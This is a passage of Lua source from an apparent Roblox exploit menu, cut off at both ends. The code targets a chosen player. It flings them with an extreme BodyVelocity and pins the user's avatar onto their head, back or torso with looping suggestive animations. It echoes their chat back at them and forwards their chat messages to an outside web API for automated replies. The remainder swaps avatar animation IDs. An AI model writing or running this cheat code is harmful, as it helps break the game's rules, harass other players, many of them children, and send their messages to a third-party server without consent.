                                            TeleportPlayer(PlayersService[TargetPlayerName].Character.Humanoid.RootPart, CFrame.new(CurrentValue[1]), CFrame.Angles(CurrentValue[2], 0, 0))
                                            task.wait()
                                        end
                                    else
                                        HeightIncrement = HeightIncrement + 100
                                        local VectorIteratorFunction, VectorTableToIterate, CurrentIndex = ipairs({
                                            Vector3.new(0, 1.5, 0),
                                            Vector3.new(0, - 1.5, 0),
                                            Vector3.new(2.25, 1.5, - 2.25),
                                            Vector3.new(- 2.25, - 1.5, 2.25),
                                            Vector3.new(0, 1.5, 0),
                                            Vector3.new(0, - 1.5, 0)
                                        })
                                        while true do
                                            local CurrentValue
                                            CurrentIndex, CurrentValue = VectorIteratorFunction(VectorTableToIterate, CurrentIndex)
                                            if CurrentIndex == nil then
                                                break
                                            end
                                            TeleportPlayer(PlayersService[TargetPlayerName].Character.Humanoid.RootPart, CFrame.new(CurrentValue) + PlayersService[TargetPlayerName].Character.Humanoid.MoveDirection * (PlayersService[TargetPlayerName].Character.Humanoid.RootPart.Velocity.Magnitude / 1.25), CFrame.Angles(math.rad(HeightIncrement), 0, 0))
                                            task.wait()
                                        end
                                    end
                                    Game.Players.LocalPlayer.Character.Humanoid.Sit = false
                                    if PlayersService[TargetPlayerName].Character:FindFirstChild("Head") then
                                        Workspace.CurrentCamera.CameraSubject = PlayersService[TargetPlayerName].Character.Head
                                    end
                                end
                            end)
                        until FlingTargetButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0)
                    end
                    local FlingerBodyVelocity = Instance.new("BodyVelocity")
                    FlingerBodyVelocity.Name = "Flinger"
                    FlingerBodyVelocity.Parent = Game.Players.LocalPlayer.Character.Humanoid.RootPart
                    FlingerBodyVelocity.Velocity = Vector3.new(900000000, 900000000, 900000000)
                    FlingerBodyVelocity.MaxForce = Vector3.new(1 / 0, 1 / 0, 1 / 0)
                    Game.Players.LocalPlayer.Character.Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
                    ToggleAntiFling()
                    FlingerBodyVelocity:Destroy()
                    Game.Players.LocalPlayer.Character.Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
                    Workspace.CurrentCamera.CameraSubject = Game.Players.LocalPlayer.Character.Humanoid
                    repeat
                        Game.Players.LocalPlayer.Character.Humanoid.RootPart.CFrame = getgenv().OldPos * CFrame.new(0, 0.5, 0)
                        Game.Players.LocalPlayer.Character:SetPrimaryPartCFrame(getgenv().OldPos * CFrame.new(0, 0.5, 0))
                        Game.Players.LocalPlayer.Character.Humanoid:ChangeState("GettingUp")
                        table.foreach(Game.Players.LocalPlayer.Character:GetChildren(), function(_, CharacterPart)
                            if CharacterPart:IsA("BasePart") then
                                local ZeroVector = Vector3.new()
                                CharacterPart.RotVelocity = Vector3.new()
                                CharacterPart.Velocity = ZeroVector
                            end
                        end)
                        task.wait()
                    until (Game.Players.LocalPlayer.Character.Humanoid.RootPart.Position - getgenv().OldPos.Position).Magnitude < 25
                    Workspace.FallenPartsDestroyHeight = getgenv().FPDH
                    if Game.Players.LocalPlayer.Character.Humanoid.Sit then
                        wait(1)
                        Game.Players.LocalPlayer.Character.Humanoid.Sit = false
                    end
                end
            end
        end
    end)
    ViewTargetButton.MouseButton1Click:Connect(function()
        if TargetPlayerName ~= nil then
            ChangeToggleColor(ViewTargetButton)
            if ViewTargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                local PartsIterator, CharacterParts, CurrentPart = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
                while true do
                    local IteratorResult
                    CurrentPart, IteratorResult = PartsIterator(CharacterParts, CurrentPart)
                    if CurrentPart == nil then
                        break
                    end
                    IteratorResult:Stop()
                end
                FocusTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                FlingTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                HeadsitTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                StandTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                BackpackTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                local VerticalOffset = - 1
                local HorizontalOffset = - 2
                local OffsetIncrement = 0.1
                repeat
                    pcall(function()
                        local TargetTorso = PlayersService[TargetPlayerName].Character:FindFirstChild("Torso") or PlayersService[TargetPlayerName].Character:FindFirstChild("UpperTorso")
                        if TargetTorso.Name == "Torso" then
                            VerticalOffset = - 0.75
                        end
                        LocalPlayer.Character.Humanoid.Sit = true
                        GetRoot(LocalPlayer).CFrame = TargetTorso.CFrame * CFrame.new(0, VerticalOffset, HorizontalOffset) * CFrame.Angles(math.rad(270), 0, 0)
                        GetRoot(LocalPlayer).Velocity = Vector3.new(0, 0, 0)
                        HorizontalOffset = HorizontalOffset + OffsetIncrement
                        if HorizontalOffset >= - 1 or HorizontalOffset <= - 2 then
                            OffsetIncrement = - OffsetIncrement
                        end
                    end)
                    task.wait()
                until ViewTargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(255, 0, 0)
                GetRoot(LocalPlayer).Parent.Humanoid.Sit = false
            end
        end
    end)
    ViewTargetButton.MouseButton1Click:Connect(function()
        if TargetPlayerName ~= nil then
            ChangeToggleColor(ViewTargetButton)
            if ViewTargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                repeat
                    pcall(function()
                        Game.Workspace.CurrentCamera.CameraSubject = PlayersService[TargetPlayerName].Character.Humanoid
                    end)
                    task.wait()
                until ViewTargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(255, 0, 0)
                Game.Workspace.CurrentCamera.CameraSubject = LocalPlayer.Character.Humanoid
            end
        end
    end)
    FocusTargetButton.MouseButton1Click:Connect(function()
        if TargetPlayerName ~= nil then
            ChangeToggleColor(FocusTargetButton)
            if FocusTargetButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                if AutoResponder then
                    AutoResponder:Disconnect()
                end
            else
                AutoResponder = Game:GetService("TextChatService").MessageReceived:Connect(function(ChatMessage)
                    if ChatMessage.TextSource and ChatMessage.TextSource.UserId == PlayersService[TargetPlayerName].UserId then
                        task.wait(0.001)
                        local HttpRequest = Request
                        local RequestOptions = {
                            Url = "https://roblox-aiii.vercel.app/api/chat",
                            Method = "POST",
                            Headers = {
                                ["Content-Type"] = "application/json"
                            },
                            Body = HttpService:JSONEncode({
                                Question = tostring(ChatMessage.Text)
                            })
                        }
                        local HttpResponse = HttpRequest(RequestOptions)
                        Send(Game:GetService("HttpService"):JSONDecode(HttpResponse.Body).Response)
                    end
                end)
            end
        end
    end)
    TargetButton.MouseButton1Click:Connect(function()
        if TargetPlayerName ~= nil then
            ChangeToggleColor(TargetButton)
            if TargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                ViewTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                FocusTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                HeadsitTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                FlingTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                StandTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                BackpackTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                repeat
                    pcall(function()
                        local TargetTorso = PlayersService[TargetPlayerName].Character:FindFirstChild("Torso") or PlayersService[TargetPlayerName].Character:FindFirstChild("UpperTorso")
                        if GetRoot(LocalPlayer).Parent.Humanoid.RigType.Name ~= "R15" or not GetRoot(LocalPlayer).Parent.Humanoid.Sit then
                            if GetRoot(LocalPlayer).Parent.Humanoid.Sit and not CheckAnim("148840371") then
                                PlayAnim(148840371, 0, 3.7)
                            end
                        elseif not CheckAnim("5918726674") then
                            PlayAnim(5918726674, 0, 2)
                        end
                        GetRoot(LocalPlayer).Parent.Humanoid.Sit = true
                        GetRoot(LocalPlayer).CFrame = TargetTorso.CFrame * CFrame.new(0, 0, 1)
                        GetRoot(LocalPlayer).Velocity = Vector3.new(0, 0, 0)
                    end)
                    Workspace.FallenPartsDestroyHeight = 0 / 0
                    task.wait()
                until TargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(255, 0, 0)
                Workspace.FallenPartsDestroyHeight = - 500
                StopAnim()
                GetRoot(LocalPlayer).Parent.Humanoid.Sit = false
            end
        end
    end)
    HeadsitTargetButton.MouseButton1Click:Connect(function()
        if TargetPlayerName ~= nil then
            ChangeToggleColor(HeadsitTargetButton)
            if HeadsitTargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                ViewTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                FocusTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                FlingTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                StandTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                BackpackTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                repeat
                    pcall(function()
                        local TargetHead = PlayersService[TargetPlayerName].Character.Head
                        LocalPlayer.Character.Humanoid.Sit = true
                        GetRoot(LocalPlayer).CFrame = TargetHead.CFrame * CFrame.new(0, 2, 0)
                        GetRoot(LocalPlayer).Velocity = Vector3.new(0, 0, 0)
                    end)
                    task.wait()
                until HeadsitTargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(255, 0, 0)
                GetRoot(LocalPlayer).Parent.Humanoid.Sit = false
            end
        end
    end)
    StandTargetButton.MouseButton1Click:Connect(function()
        if TargetPlayerName ~= nil then
            ChangeToggleColor(StandTargetButton)
            ViewTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            FocusTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            FlingTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            HeadsitTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            BackpackTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            if StandTargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                local PlayerIterator, PlayerList, CurrentPlayer = pairs(Game.Players.LocalPlayer.Character.Humanoid:GetPlayingAnimationTracks())
                while true do
                    local LoopControl
                    CurrentPlayer, LoopControl = PlayerIterator(PlayerList, CurrentPlayer)
                    if CurrentPlayer == nil then
                        break
                    end
                    LoopControl:Stop()
                end
                local SitOffset = - 2
                local OffsetIncrement = 0.3
                repeat
                    task.wait(0.01)
                    pcall(function()
                        GetRoot(LocalPlayer).Parent.Humanoid.Sit = true
                        GetRoot(LocalPlayer).CFrame = PlayersService[TargetPlayerName].Character.Head.CFrame * CFrame.new(0, 0.7, SitOffset) * CFrame.Angles(0, math.rad(180), 0)
                        GetRoot(LocalPlayer).Velocity = Vector3.new(0, 0, 0)
                        SitOffset = SitOffset + OffsetIncrement
                        if SitOffset >= - 1 or SitOffset <= - 2 then
                            OffsetIncrement = - OffsetIncrement
                        end
                    end)
                until StandTargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(255, 0, 0)
                GetRoot(LocalPlayer).Parent.Humanoid.Sit = false
            end
        end
    end)
    BackpackTargetButton.MouseButton1Click:Connect(function()
        if TargetPlayerName ~= nil then
            ChangeToggleColor(BackpackTargetButton)
            ViewTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            FocusTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            FlingTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            HeadsitTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            StandTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            if BackpackTargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                repeat
                    pcall(function()
                        local TargetRootPart = GetRoot(PlayersService[TargetPlayerName])
                        LocalPlayer.Character.Humanoid.Sit = true
                        GetRoot(LocalPlayer).CFrame = TargetRootPart.CFrame * CFrame.new(0, 0, 1.2) * CFrame.Angles(0, - 3, 0)
                        GetRoot(LocalPlayer).Velocity = Vector3.new(0, 0, 0)
                    end)
                    task.wait()
                until BackpackTargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(255, 0, 0)
                GetRoot(LocalPlayer).Parent.Humanoid.Sit = false
            end
        end
    end)
    TargetButton.MouseButton1Click:Connect(function()
        if TargetPlayerName ~= nil then
            ChangeToggleColor(TargetButton)
            ViewTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            FocusTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            FlingTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            TargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            HeadsitTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            StandTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            BackpackTargetButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
            if TargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                Spawn(function()
                    Workspace.FallenPartsDestroyHeight = 0 / 0
                    while TargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) do
                        pcall(function()
                            if Game.Players.LocalPlayer.Character.Humanoid.Health > 0 then
                                if Game.Players.LocalPlayer.Character.Humanoid.RigType ~= Enum.HumanoidRigType.RigTypeR6 then
                                    if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
                                        PlayAnim(698251653, 0.6, 0.4, true)
                                        task.wait(0.16)
                                    end
                                else
                                    PlayAnim(72042024, 0.675, 1, true)
                                    wait(0.4)
                                end
                            end
                        end)
                        task.wait()
                    end
                    StopAnim()
                end)
                repeat
                    pcall(function()
                        if Game.Players.LocalPlayer.Character.Humanoid.Health > 0 then
                            local TargetRootPart = GetRoot(PlayersService[TargetPlayerName])
                            Game.Players.LocalPlayer.Character.Humanoid:ChangeState("GettingUp")
                            if not Game.Players.LocalPlayer.Character.Humanoid.Sit then
                                Game.Players.LocalPlayer.Character.Humanoid.Sit = true
                            end
                            GetRoot(LocalPlayer).CFrame = TargetRootPart.CFrame * CFrame.new(0, 1, - 3) * CFrame.Angles(0, math.pi, 0)
                            GetRoot(LocalPlayer).Velocity = Vector3.new(0, 0, 0)
                        end
                    end)
                    task.wait()
                until TargetButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(255, 0, 0)
                Workspace.FallenPartsDestroyHeight = - 500
                Game.Players.LocalPlayer.Character.Humanoid.Sit = false
            end
        end
    end)
    RepeatTalkButton.MouseButton1Click:Connect(function()
        if TargetPlayerName ~= nil then
            ChangeToggleColor(RepeatTalkButton)
            if RepeatTalkButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                if TalkRepeater then
                    TalkRepeater:Disconnect()
                end
            else
                TalkRepeater = Game:GetService("TextChatService").MessageReceived:Connect(function(ChatMessage)
                    if ChatMessage.TextSource and ChatMessage.TextSource.UserId == PlayersService[TargetPlayerName].UserId then
                        Send(ChatMessage.Text)
                    end
                end)
            end
        end
    end)
    TeleportTargetButton.MouseButton1Click:Connect(function()
        if TargetPlayerName ~= nil then
            TeleportTO(0, 0, 0, PlayersService[TargetPlayerName], nil)
        end
    end)
    TargetNameInput.FocusLost:Connect(function()
        local TargetPlayerName = FindPlayerByName(TargetNameInput.Text)
        UpdateTarget(TargetPlayerName)
    end)
    AnimationButton2.MouseButton1Click:Connect(function()
        AnimationsSection.Visible = false
        DancingSectionFrame.Visible = false
        MovingSectionFrame.Visible = true
    end)
    ChoseAnimationButton1.MouseButton1Click:Connect(function()
        AnimationsSection.Visible = false
        MovingSectionFrame.Visible = false
        DancingSectionFrame.Visible = true
    end)
    VampireAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateControllerR15 = LocalPlayer.Character.Animate
            AnimateControllerR15.Disabled = true
            StopAnim()
            AnimateControllerR15.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=1083445855"
            AnimateControllerR15.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=1083450166"
            AnimateControllerR15.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=1083473930"
            AnimateControllerR15.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=1083462077"
            AnimateControllerR15.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=1083455352"
            AnimateControllerR15.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=1083439238"
            AnimateControllerR15.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=1083443587"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateControllerR15.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    HeroAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateControllerR6 = LocalPlayer.Character.Animate
            AnimateControllerR6.Disabled = true
            StopAnim()
            AnimateControllerR6.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=616111295"
            AnimateControllerR6.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=616113536"
            AnimateControllerR6.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=616122287"
            AnimateControllerR6.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=616117076"
            AnimateControllerR6.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=616115533"
            AnimateControllerR6.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=616104706"
            AnimateControllerR6.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=616108001"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateControllerR6.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    DefaultAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateModule = LocalPlayer.Character.Animate
            AnimateModule.Disabled = true
            StopAnim()
            AnimateModule.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=2510196951"
            AnimateModule.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=2510197257"
            AnimateModule.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=2510202577"
            AnimateModule.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=2510198475"
            AnimateModule.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=2510197830"
            AnimateModule.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=2510192778"
            AnimateModule.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=2510195892"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateModule.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    ZombieClassicAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateModule = LocalPlayer.Character.Animate
            AnimateModule.Disabled = true
            StopAnim()
            AnimateModule.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=616158929"
            AnimateModule.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=616160636"
            AnimateModule.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=616168032"
            AnimateModule.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=616163682"
            AnimateModule.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=616161997"
            AnimateModule.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=616156119"
            AnimateModule.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=616157476"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateModule.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    MageAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateInstance1 = LocalPlayer.Character.Animate
            AnimateInstance1.Disabled = true
            StopAnim()
            AnimateInstance1.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=707742142"
            AnimateInstance1.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=707855907"
            AnimateInstance1.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=707897309"
            AnimateInstance1.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=707861613"
            AnimateInstance1.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=707853694"
            AnimateInstance1.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=707826056"
            AnimateInstance1.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=707829716"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateInstance1.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    GhostAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateInstance2 = LocalPlayer.Character.Animate
            AnimateInstance2.Disabled = true
            StopAnim()
            AnimateInstance2.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=616006778"
            AnimateInstance2.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=616008087"
            AnimateInstance2.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=616010382"
            AnimateInstance2.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=616013216"
            AnimateInstance2.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=616008936"
            AnimateInstance2.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=616003713"
            AnimateInstance2.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=616005863"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateInstance2.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    ElderAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateModule = LocalPlayer.Character.Animate
            AnimateModule.Disabled = true
            StopAnim()
            AnimateModule.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=845397899"
            AnimateModule.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=845400520"
            AnimateModule.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=845403856"
            AnimateModule.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=845386501"
            AnimateModule.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=845398858"
            AnimateModule.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=845392038"
            AnimateModule.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=845396048"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateModule.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    RobotAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateModule = LocalPlayer.Character.Animate
            AnimateModule.Disabled = true
            StopAnim()
            AnimateModule.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=616088211"
            AnimateModule.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=616089559"
            AnimateModule.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=616095330"
            AnimateModule.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=616091570"
            AnimateModule.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=616090535"
            AnimateModule.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=616086039"
            AnimateModule.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=616087089"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateModule.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    BubblyAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateInstance1 = LocalPlayer.Character.Animate
            AnimateInstance1.Disabled = true
            StopAnim()
            AnimateInstance1.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=910004836"
            AnimateInstance1.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=910009958"
            AnimateInstance1.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=910034870"
            AnimateInstance1.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=910025107"
            AnimateInstance1.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=910016857"
            AnimateInstance1.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=910001910"
            AnimateInstance1.Swimidle.SwimIdle.AnimationId = "http://www.roblox.com/asset/?id=910030921"
            AnimateInstance1.Swim.Swim.AnimationId = "http://www.roblox.com/asset/?id=910028158"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateInstance1.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    LevitationAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateInstance2 = LocalPlayer.Character.Animate
            AnimateInstance2.Disabled = true
            StopAnim()
            AnimateInstance2.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=616006778"
            AnimateInstance2.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=616008087"
            AnimateInstance2.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=616013216"
            AnimateInstance2.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=616010382"
            AnimateInstance2.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=616008936"
            AnimateInstance2.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=616003713"
            AnimateInstance2.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=616005863"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateInstance2.Disabled = false
        else
            SendNotify("System VR7", "\239\191\189\216\172\216\168 \216\167\217\134 \216\170\217\131\217\136\217\134 R15", 7)
        end
    end)
    AstronautAnimButton.MouseButton1Click:Connect(function()
        if Game.Players.LocalPlayer.Character.Humanoid.RigType == Enum.HumanoidRigType.IsR15RigType then
            local AnimateControllerR15 = LocalPlayer.Character.Animate
            AnimateControllerR15.Disabled = true
            StopAnim()
            AnimateControllerR15.Idle.Animation1.AnimationId = "http://www.roblox.com/asset/?id=891621366"
            AnimateControllerR15.Idle.Animation2.AnimationId = "http://www.roblox.com/asset/?id=891633237"
            AnimateControllerR15.Walk.WalkAnim.AnimationId = "http://www.roblox.com/asset/?id=891667138"
            AnimateControllerR15.Run.RunAnim.AnimationId = "http://www.roblox.com/asset/?id=891636393"
            AnimateControllerR15.Jump.JumpAnim.AnimationId = "http://www.roblox.com/asset/?id=891627522"
            AnimateControllerR15.Climb.ClimbAnim.AnimationId = "http://www.roblox.com/asset/?id=891609353"
            AnimateControllerR15.Fall.FallAnim.AnimationId = "http://www.roblox.com/asset/?id=891617961"
            LocalPlayer.Character.Humanoid:ChangeState(3)
            AnimateControllerR15.Disabled = false
        else
